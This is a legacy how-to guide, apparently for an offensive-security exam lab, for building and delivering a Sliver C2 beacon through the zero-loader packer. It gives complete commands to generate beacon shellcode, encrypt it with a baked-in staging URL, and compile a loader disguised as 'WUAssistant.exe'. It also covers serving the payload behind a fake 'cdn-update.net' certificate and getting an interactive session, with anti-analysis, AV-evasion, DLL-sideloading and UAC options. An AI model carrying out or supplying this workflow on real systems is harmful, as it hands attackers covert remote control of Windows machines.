# zero-loader packer usage (with Sliver)

> **SUPERSEDED (2026-12-25)**: the canonical exam skill version of this document
> lives at `collection/payload-zero-loader.md`. If this file and that skill
> disagree, the collection skill wins (precedence: `collection/README.md`).
> Kept as legacy reference.


## 2) Two machines, two Kali IPs

- **Kali** - connected to BOTH the OSAI network and the local LAN:
  - `<KALI_OSAI_IP>` - Kali's IP on the OSAI/target network (usually `tun0`,
    via `ip a`). The ONLY IP a target can reach, so it is the only address ever
    baked into a payload (staging URL, C2 endpoint).
  - `<KALI_LOCAL_IP>` - Kali's IP on the local LAN shared with the Windows dev
    machine. Used ONLY for scp transfers - never appears in a payload.
- **Windows dev VM** - local LAN only, NEVER connected to the OSAI network. Its
  only job is building: pull `beac.bin` from Kali, run `Encrypt.py` +
  `build.bat`, push the artifacts back to Kali.
  - Build requirements: Windows 10/11 x64, VS 2022+ (MSVC + ml64, path
    auto-detected by `build.bat`), Python 3.x,
    `git clone https://github.com/xAL6/zero-loader`, scp (OpenSSH client ships
    with Windows 10+ / Git Bash).

Artifact flow (build on Windows, serve on Kali):

```
Kali: beac.bin ──scp──> Windows: Encrypt.py + build.bat ──scp──> Kali: payload.dat + WUAssistant.exe
(scp both ways uses <KALI_LOCAL_IP>; every address baked into a payload is <KALI_OSAI_IP>)
```

## 3) Workflow with Sliver

### 3.1 Kali - listener + beacon shellcode

```
sliver > mtls                                                  # mTLS listener, tcp/8888
sliver > generate beacon --mtls <KALI_OSAI_IP>:8888 --os windows --arch amd64 --format shellcode --seconds 60 --jitter 30 --save . -N beac
```

- Produces `beac.bin` in the directory the sliver console was started from
  (`--save .`; `implants` lists all builds if the path is lost).

### 3.2 Windows dev VM - pull beac.bin from Kali (over the local LAN)

```
scp <kali-user>@<KALI_LOCAL_IP>:<sliver-console-dir>/beac.bin .    # run inside the zero-loader repo root
```

- `<KALI_LOCAL_IP>` is Kali's LAN interface (e.g. eth0, shown by `ip a`).
- Alternative: `python3 -m http.server 8000` on Kali in the beac.bin directory,
  then download on Windows via browser or PowerShell.

### 3.3 Windows dev VM - encrypt the shellcode

```
python Encrypt.py beac.bin --url https://<KALI_OSAI_IP>:8443/payload.dat
```

- **The URL MUST use `<KALI_OSAI_IP>`, NOT `<KALI_LOCAL_IP>`**: the URL is
  compiled into the loader for the TARGET to fetch over the OSAI network. The
  Windows machine cannot reach that URL - expected and fine, never "fix" it.
- Writes `payload.dat` (encrypted + compressed payload) and auto-generates
  `Payload.h` (per-build keys, nonce, staging URL) - never edit `Payload.h`.
- Output filename defaults to the URL basename; override with `--out <file>`.

### 3.4 Windows dev VM - build the loader (RWX flag REQUIRED for Sliver)

Sliver implants are Go-based and need RWX pages:

```
set CFLAGS_EXTRA=/DRWX_SHELLCODE
build.bat                                   # EXE loader -> WUAssistant.exe
build.bat uac                               # same, with requireAdministrator manifest
```

- Re-run steps 3.3 + 3.4 for every delivery - each run is a brand-new binary.

### 3.5 Windows dev VM -> Kali - upload the artifacts (over the local LAN)

```
mkdir -p ~/stage                             # once, on Kali
scp payload.dat WUAssistant.exe <kali-user>@<KALI_LOCAL_IP>:~/stage/
```

- From here everything lives on Kali; the Windows dev VM is done.

### 3.6 Kali - stage payload.dat over HTTPS

Serve `~/stage` (self-signed is fine - the loader bypasses cert validation):

```
cd ~/stage
openssl req -x509 -newkey rsa:2048 -keyout key.pem -out cert.pem -days 30 -nodes -subj "/CN=cdn-update.net"
openssl s_server -accept 8443 -key key.pem -cert cert.pem -WWW
```

- The target fetches `https://<KALI_OSAI_IP>:8443/payload.dat`; the file must
  be up BEFORE the target runs the EXE - no download, no execution.
- Self-test on Kali: `curl -k https://<KALI_OSAI_IP>:8443/payload.dat -o /dev/null -w '%{http_code}\n'` -> `200`.

### 3.7 Target - execute; then beacon -> session in Sliver

1. Deliver `WUAssistant.exe` (already on Kali) to the target and run it (loader
   stages `payload.dat`, then the Sliver beacon shellcode runs in memory).
2. `sliver > beacons` shows the first check-in (up to `--seconds 60` wait).
3. Get an interactive session: `use <beacon>` then `interactive`
   (full minimal-C2 flow: `reference/sliver-usage.md`).

## 4) Build flags (`Common.h` or `CFLAGS_EXTRA=/D<FLAG>`)

```
DEBUG                   Off   logging to debug.log, skips anti-analysis
RWX_SHELLCODE           Off   PAGE_EXECUTE_READWRITE for Go implants (REQUIRED for Sliver)
BUILD_DLL               Off   DLL sideload variant (set by `build.bat sideload`)
REQUIRE_ELEVATION       Off   self-relaunch UAC for the sideload DLL
ENABLE_SYNTHETIC_STACK  Off   1 MB fake stack swap (off by default; validate first)
```

## 5) Notes

- Windows 10/11 x64 targets only.
- The loader is stage-2 delivery: EXE + reachable `payload.dat` are both needed.
- The Windows dev VM never needs OSAI-network reach: it only talks to
  `<KALI_LOCAL_IP>` for scp, while every address baked into the payload
  (`Encrypt.py --url`, `generate --mtls`) is the OSAI-side `<KALI_OSAI_IP>`.
- Optional variants (same Encrypt.py step): DLL sideloading via
  `SideloadGen.py <target>.dll` + `build.bat sideload <target>.dll [uac]`
  (proxy DLL + export forwarding + version-info cloning), and a local Flask
  web console (`web/run.bat`, 127.0.0.1 only).

## 6) Troubleshooting

- Loader runs but no beacon, no fetch in the s_server console: the staging URL
  was baked with `<KALI_LOCAL_IP>` - the target cannot reach the LAN; rebuild
  from step 3.3 with `<KALI_OSAI_IP>`.
- Beacon staged and ran but never checks in: mtls endpoint wrong or listener
  down - verify `jobs` and that the beacon was generated with
  `--mtls <KALI_OSAI_IP>:8888`.
- scp fails: those transfers must use `<KALI_LOCAL_IP>` - `<KALI_OSAI_IP>` is
  not reachable from the LAN side.
- Staging check: `curl -k https://<KALI_OSAI_IP>:8443/payload.dat` from Kali
  must return 200 while `openssl s_server` is running.
- Suspect AV/emulation interference: rebuild with `DEBUG` for `debug.log`
  (skips anti-analysis), or regenerate a fresh binary (steps 3.3 + 3.4).
- Sliver side: regenerate with `--debug` and check `beacons`/`tasks`.
